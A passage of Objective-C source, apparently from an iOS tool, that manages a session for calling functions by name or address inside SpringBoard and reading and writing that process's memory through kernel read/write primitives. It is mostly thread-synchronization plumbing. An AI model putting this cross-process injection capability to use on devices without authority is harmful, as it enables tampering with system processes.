    gRCDuoGeneral.errorCode = 0;
    gRCDuoGeneral.errorMessage[0] = '\0';
    gRCDuoGeneral.targetPID = 0;
    strlcpy(gRCDuoGeneral.targetProcessName,
            (processName && processName[0]) ? processName : "SpringBoard",
            sizeof(gRCDuoGeneral.targetProcessName));
    gRCDuoGeneral.generation = 0;
    gRCDuoGeneralLogger = logger;
    int createResult = pthread_create(&gRCDuoGeneral.thread, NULL,
                                      RCDuoGeneralThreadMain, NULL);
    if (createResult != 0) {
        gRCDuoGeneral.threadStarted = NO;
        gRCDuoGeneral.failed = YES;
        RCDuoGeneralStoreErrorLocked(192, RCError(192,
            @"could not create the Duo general session thread"));
        pthread_cond_broadcast(&gRCDuoGeneral.cond);
        pthread_mutex_unlock(&gRCDuoGeneral.mutex);
        pthread_mutex_unlock(&gRCDuoGeneral.apiMutex);
        gRCDuoGeneralLogger = nil;
        if (error) *error = RCError(192,
            @"could not create the Duo general session thread");
        return NO;
    }
    // Bounded wait: an unbounded cond_wait here held apiMutex forever when a
    // second session stalled in worker/carrier I/O (issue #399), leaving
    // force-quit as the only way out. Keep apiMutex released on timeout and do
    // NOT join a thread that never reached ready; threadStarted stays YES until
    // its thread main exits, preventing a concurrent second session thread.
    struct timespec hardDeadline = {0};
    BOOL haveDeadline = RCDuoGeneralDeadlineAfterSeconds(
        kRCDuoGeneralStartTimeoutSeconds, &hardDeadline);
    uint64_t waitStartNs = clock_gettime_nsec_np(CLOCK_UPTIME_RAW);
    unsigned nextLogSeconds = kRCDuoGeneralStartLogIntervalSeconds;
    BOOL timedOut = NO;
    while (!gRCDuoGeneral.ready && !gRCDuoGeneral.failed) {
        if (!haveDeadline) {
            pthread_cond_wait(&gRCDuoGeneral.cond, &gRCDuoGeneral.mutex);
            continue;
        }
        struct timespec slice = {0};
        RCDuoGeneralDeadlineAfterSeconds(kRCDuoGeneralStartLogIntervalSeconds,
                                         &slice);
        if (slice.tv_sec > hardDeadline.tv_sec ||
            (slice.tv_sec == hardDeadline.tv_sec &&
             slice.tv_nsec > hardDeadline.tv_nsec)) {
            slice = hardDeadline;
        }
        pthread_cond_timedwait(&gRCDuoGeneral.cond, &gRCDuoGeneral.mutex,
                               &slice);
        if (gRCDuoGeneral.ready || gRCDuoGeneral.failed) break;
        if (RCDuoGeneralDeadlinePassed(&hardDeadline)) {
            timedOut = YES;
            break;
        }
        uint64_t elapsedS = (clock_gettime_nsec_np(CLOCK_UPTIME_RAW) -
                             waitStartNs) / NSEC_PER_SEC;
        if (elapsedS >= nextLogSeconds) {
            nextLogSeconds = (unsigned)elapsedS +
                kRCDuoGeneralStartLogIntervalSeconds;
            RCLog(logger, @"RC DUO START waiting for ready elapsed_s=%llu",
                  (unsigned long long)elapsedS);
        }
    }
    if (timedOut) {
        gRCDuoGeneral.stop = YES;
        gRCDuoGeneral.commandPending = NO;
        atomic_store(&gRCDuoGeneralStartStalled, YES);
        pthread_cond_broadcast(&gRCDuoGeneral.cond);
        pthread_mutex_unlock(&gRCDuoGeneral.mutex);
        gRCDuoGeneralLogger = nil;
        pthread_mutex_unlock(&gRCDuoGeneral.apiMutex);
        RCLog(logger, @"RC DUO START timeout=1 wait_s=%d reopen_required=1",
              kRCDuoGeneralStartTimeoutSeconds);
        if (error) *error = RCError(237, [NSString stringWithFormat:
            @"Duo SpringBoard session did not become ready within %d s; "
             "close Samae and open it again before retrying",
             kRCDuoGeneralStartTimeoutSeconds]);
        return NO;
    }
    BOOL success = gRCDuoGeneral.ready && !gRCDuoGeneral.failed;
    if (success) {
        pthread_mutex_unlock(&gRCDuoGeneral.mutex);
        pthread_mutex_unlock(&gRCDuoGeneral.apiMutex);
        return YES;
    }
    int failureCode = gRCDuoGeneral.errorCode ?: 193;
    char failureMessage[512];
    memcpy(failureMessage, gRCDuoGeneral.errorMessage,
           sizeof(failureMessage));
    pthread_mutex_unlock(&gRCDuoGeneral.mutex);
    pthread_join(gRCDuoGeneral.thread, NULL);
    pthread_mutex_lock(&gRCDuoGeneral.mutex);
    gRCDuoGeneral.threadStarted = NO;
    gRCDuoGeneral.active = NO;
    gRCDuoGeneral.ready = NO;
    pthread_cond_broadcast(&gRCDuoGeneral.cond);
    pthread_mutex_unlock(&gRCDuoGeneral.mutex);
    gRCDuoGeneralLogger = nil;
    pthread_mutex_unlock(&gRCDuoGeneral.apiMutex);
    if (error) *error = RCError(failureCode,
        [NSString stringWithUTF8String:failureMessage] ?:
            @"Duo general session failed");
    return NO;
}

void krw_duo_general_session_stop(void) {
    pthread_once(&gRCDuoGeneralInitOnce, RCDuoGeneralInitOnce);
    pthread_mutex_lock(&gRCDuoGeneral.apiMutex);
    pthread_mutex_lock(&gRCDuoGeneral.mutex);
    if (!gRCDuoGeneral.threadStarted) {
        pthread_mutex_unlock(&gRCDuoGeneral.mutex);
        pthread_mutex_unlock(&gRCDuoGeneral.apiMutex);
        return;
    }
    gRCDuoGeneral.stop = YES;
    pthread_cond_broadcast(&gRCDuoGeneral.cond);
    struct timespec deadline = {0};
    BOOL haveDeadline = RCDuoGeneralDeadlineAfterSeconds(
        kRCDuoGeneralStopTimeoutSeconds, &deadline);
    while (gRCDuoGeneral.threadStarted) {
        if (!haveDeadline) {
            pthread_cond_wait(&gRCDuoGeneral.cond, &gRCDuoGeneral.mutex);
            continue;
        }
        pthread_cond_timedwait(&gRCDuoGeneral.cond, &gRCDuoGeneral.mutex,
                               &deadline);
        if (!gRCDuoGeneral.threadStarted) break;
        if (RCDuoGeneralDeadlinePassed(&deadline)) break;
    }
    BOOL exited = !gRCDuoGeneral.threadStarted;
    if (exited) {
        gRCDuoGeneral.threadStarted = NO;
        gRCDuoGeneral.active = NO;
        gRCDuoGeneral.ready = NO;
        gRCDuoGeneral.commandPending = NO;
        gRCDuoGeneral.commandDone = YES;
        pthread_cond_broadcast(&gRCDuoGeneral.cond);
    } else {
        // Thread did not exit within the budget: leave threadStarted set so
        // no second session spawns over it, and require a fresh process.
        atomic_store(&gRCDuoGeneralStartStalled, YES);
    }
    pthread_mutex_unlock(&gRCDuoGeneral.mutex);
    if (!exited) {
        RCLog(gRCDuoGeneralLogger,
              @"RC DUO STOP timeout=1 thread_still_running=1 reopen_required=1");
    }
    gRCDuoGeneralLogger = nil;
    pthread_mutex_unlock(&gRCDuoGeneral.apiMutex);
}

BOOL krw_duo_general_session_active(void) {
    // Persistent helper owns the target session; the app only holds a proxy.
    if (terminus_backend_is_helper_client())
        return terminus_backend_helper_duo_active();
    pthread_once(&gRCDuoGeneralInitOnce, RCDuoGeneralInitOnce);
    pthread_mutex_lock(&gRCDuoGeneral.mutex);
    BOOL active = gRCDuoGeneral.threadStarted &&
        gRCDuoGeneral.ready && gRCDuoGeneral.active &&
        !gRCDuoGeneral.stop;
    pthread_mutex_unlock(&gRCDuoGeneral.mutex);
    return active;
}

KRWDuoSessionLoss krw_duo_general_session_loss(void) {
    return (KRWDuoSessionLoss)atomic_load(&gRCDuoTargetLoss);
}

pid_t krw_duo_general_session_pid(void) {
    if (terminus_backend_is_helper_client()) {
        pid_t pid = 0;
        terminus_backend_helper_duo_pid(&pid);
        return pid;
    }
    pthread_once(&gRCDuoGeneralInitOnce, RCDuoGeneralInitOnce);
    pthread_mutex_lock(&gRCDuoGeneral.mutex);
    pid_t pid = gRCDuoGeneral.targetPID;
    pthread_mutex_unlock(&gRCDuoGeneral.mutex);
    return pid;
}

uint64_t krw_duo_general_session_generation(void) {
    if (terminus_backend_is_helper_client()) {
        uint64_t generation = 0;
        terminus_backend_helper_duo_generation(&generation);
        return generation;
    }
    pthread_once(&gRCDuoGeneralInitOnce, RCDuoGeneralInitOnce);
    pthread_mutex_lock(&gRCDuoGeneral.mutex);
    uint64_t generation = gRCDuoGeneral.generation;
    pthread_mutex_unlock(&gRCDuoGeneral.mutex);
    return generation;
}

static BOOL RCDuoGeneralSubmit(RCDuoGeneralCommandKind kind, const char *name,
                               uint64_t address, const uint64_t *args,
                               uint64_t targetAddress, void *buffer,
                               size_t size, uint64_t *result,
                               NSError **error) {
    pthread_once(&gRCDuoGeneralInitOnce, RCDuoGeneralInitOnce);
    pthread_mutex_lock(&gRCDuoGeneral.apiMutex);
    pthread_mutex_lock(&gRCDuoGeneral.mutex);
    if (!gRCDuoGeneral.threadStarted || !gRCDuoGeneral.ready ||
        !gRCDuoGeneral.active || gRCDuoGeneral.stop) {
        pthread_mutex_unlock(&gRCDuoGeneral.mutex);
        pthread_mutex_unlock(&gRCDuoGeneral.apiMutex);
        if (error) *error = RCError(191,
            @"Duo general session is not active");
        return NO;
    }
    gRCDuoGeneral.commandKind = kind;
    gRCDuoGeneral.name[0] = '\0';
    if (name) snprintf(gRCDuoGeneral.name, sizeof(gRCDuoGeneral.name),
                       "%s", name);
    gRCDuoGeneral.address = address;
    memset(gRCDuoGeneral.args, 0, sizeof(gRCDuoGeneral.args));
    if (args) memcpy(gRCDuoGeneral.args, args, sizeof(gRCDuoGeneral.args));
    gRCDuoGeneral.targetAddress = targetAddress;
    gRCDuoGeneral.buffer = buffer;
    gRCDuoGeneral.size = size;
    gRCDuoGeneral.commandOK = NO;
    gRCDuoGeneral.commandDone = NO;
    gRCDuoGeneral.commandPending = YES;
    gRCDuoGeneral.errorCode = 0;
    gRCDuoGeneral.errorMessage[0] = '\0';
    pthread_cond_broadcast(&gRCDuoGeneral.cond);
    while (!gRCDuoGeneral.commandDone) {
        pthread_cond_wait(&gRCDuoGeneral.cond, &gRCDuoGeneral.mutex);
    }
    BOOL ok = gRCDuoGeneral.commandOK;
    uint64_t observedResult = gRCDuoGeneral.result;
    int errorCode = gRCDuoGeneral.errorCode;
    char errorMessage[512];
    memcpy(errorMessage, gRCDuoGeneral.errorMessage, sizeof(errorMessage));
    gRCDuoGeneral.commandPending = NO;
    pthread_mutex_unlock(&gRCDuoGeneral.mutex);
    pthread_mutex_unlock(&gRCDuoGeneral.apiMutex);
    if (result) *result = observedResult;
    if (!ok && error) {
        *error = RCError(errorCode ?: 195,
            [NSString stringWithUTF8String:errorMessage] ?:
                @"Duo general command failed");
    }
    return ok;
}

BOOL krw_duo_general_call_name(const char *name, const uint64_t *args,
                               uint64_t *result, NSError **error) {
    if (!name || !name[0]) {
        if (error) *error = RCError(196,
            @"Duo general call name was empty");
        return NO;
    }
    if (terminus_backend_is_helper_client()) {
        uint64_t helperResult = 0;
        NSString *helperError = nil;
        BOOL ok = terminus_backend_helper_duo_call_name(name, args,
                                                        &helperResult,
                                                        &helperError);
        if (result) *result = helperResult;
        if (!ok && error)
            *error = RCError(196, helperError ?: @"Duo general call failed");
        return ok;
    }
    return RCDuoGeneralSubmit(RCDuoGeneralCommandCallName, name, 0, args, 0,
                              NULL, 0, result, error);
}

BOOL krw_duo_general_run_loop(unsigned milliseconds, NSError **error) {
    if (terminus_backend_is_helper_client()) {
        if (error) *error = RCError(233,
            @"the helper's session can't run the main run loop on request");
        return NO;
    }
    const uint64_t args[8] = {milliseconds, 0, 0, 0, 0, 0, 0, 0};
    return RCDuoGeneralSubmit(RCDuoGeneralCommandRunLoop, NULL, 0, args, 0,
                              NULL, 0, NULL, error);
}

void krw_duo_general_set_live_pump(BOOL enabled, unsigned sliceMs) {
    pthread_once(&gRCDuoGeneralInitOnce, RCDuoGeneralInitOnce);
    pthread_mutex_lock(&gRCDuoGeneral.mutex);
    if (enabled) {
        if (sliceMs < 5) sliceMs = 5;
        if (sliceMs > RCDuoLivePumpMaxMs) sliceMs = RCDuoLivePumpMaxMs;
        gRCDuoGeneral.livePumpMs = sliceMs;
    }
    /* Asked for once a second: only a change has to wake the session. */
    if (gRCDuoGeneral.livePump != enabled) {
        gRCDuoGeneral.livePump = enabled;
        pthread_cond_broadcast(&gRCDuoGeneral.cond);
    }
    pthread_mutex_unlock(&gRCDuoGeneral.mutex);
}

BOOL krw_duo_general_call_address(uint64_t address, const uint64_t *args,
                                  uint64_t *result, NSError **error) {
    if (terminus_backend_is_helper_client()) {
        uint64_t helperResult = 0;
        NSString *helperError = nil;
        BOOL ok = terminus_backend_helper_duo_call_address(address, args,
                                                           &helperResult,
                                                           &helperError);
        if (result) *result = helperResult;
        if (!ok && error)
            *error = RCError(196, helperError ?: @"Duo general call failed");
        return ok;
    }
    return RCDuoGeneralSubmit(RCDuoGeneralCommandCallAddress, NULL, address,
                              args, 0, NULL, 0, result, error);
}

BOOL krw_duo_general_read(uint64_t address, void *buffer, size_t size,
                          NSError **error) {
    if (!buffer && size) {
        if (error) *error = RCError(197,
            @"Duo general read buffer was NULL");
        return NO;
    }
    if (terminus_backend_is_helper_client()) {
        NSString *helperError = nil;
        BOOL ok = terminus_backend_helper_duo_read(address, buffer, size,
                                                   &helperError);
        if (!ok && error)
            *error = RCError(197, helperError ?: @"Duo general read failed");
        return ok;
    }
    return RCDuoGeneralSubmit(RCDuoGeneralCommandRead, NULL, 0, NULL, address,
                              buffer, size, NULL, error);
}

BOOL krw_duo_general_write(uint64_t address, const void *buffer, size_t size,
                           NSError **error) {
    if (!buffer && size) {
        if (error) *error = RCError(198,
            @"Duo general write buffer was NULL");
        return NO;
    }
    if (terminus_backend_is_helper_client()) {
        NSString *helperError = nil;
        BOOL ok = terminus_backend_helper_duo_write(address, buffer, size,
                                                    &helperError);
        if (!ok && error)
            *error = RCError(198, helperError ?: @"Duo general write failed");
        return ok;
    }
    return RCDuoGeneralSubmit(RCDuoGeneralCommandWrite, NULL, 0, NULL, address,
                              (void *)buffer, size, NULL, error);
}

BOOL krw_duo_remotecall_getpid(pid_t *remotePID, krw_log_block_t logger,
                               NSError **error) {
    return RCRunDuoRemoteCall(NO, NO, NO, NO, NO, "SpringBoard", nil, remotePID,
                              logger, error);
}

BOOL krw_duo_remote_call(void (^progress)(NSInteger),
                         krw_log_block_t logger, NSError **error) {
    return RCRunDuoRemoteCall(YES, NO, NO, NO, NO, "SpringBoard", progress, NULL,
                              logger, error);
}

BOOL krw_duo_five_icon_demo(krw_log_block_t logger, NSError **error) {
    return RCRunDuoRemoteCall(NO, YES, NO, NO, NO, "SpringBoard", nil, NULL,
                              logger, error);
}

BOOL krw_duo_memory_probe(krw_log_block_t logger, NSError **error) {
    return RCRunDuoRemoteCall(NO, NO, YES, NO, YES, "SpringBoard", nil, NULL,
                              logger, error);
}
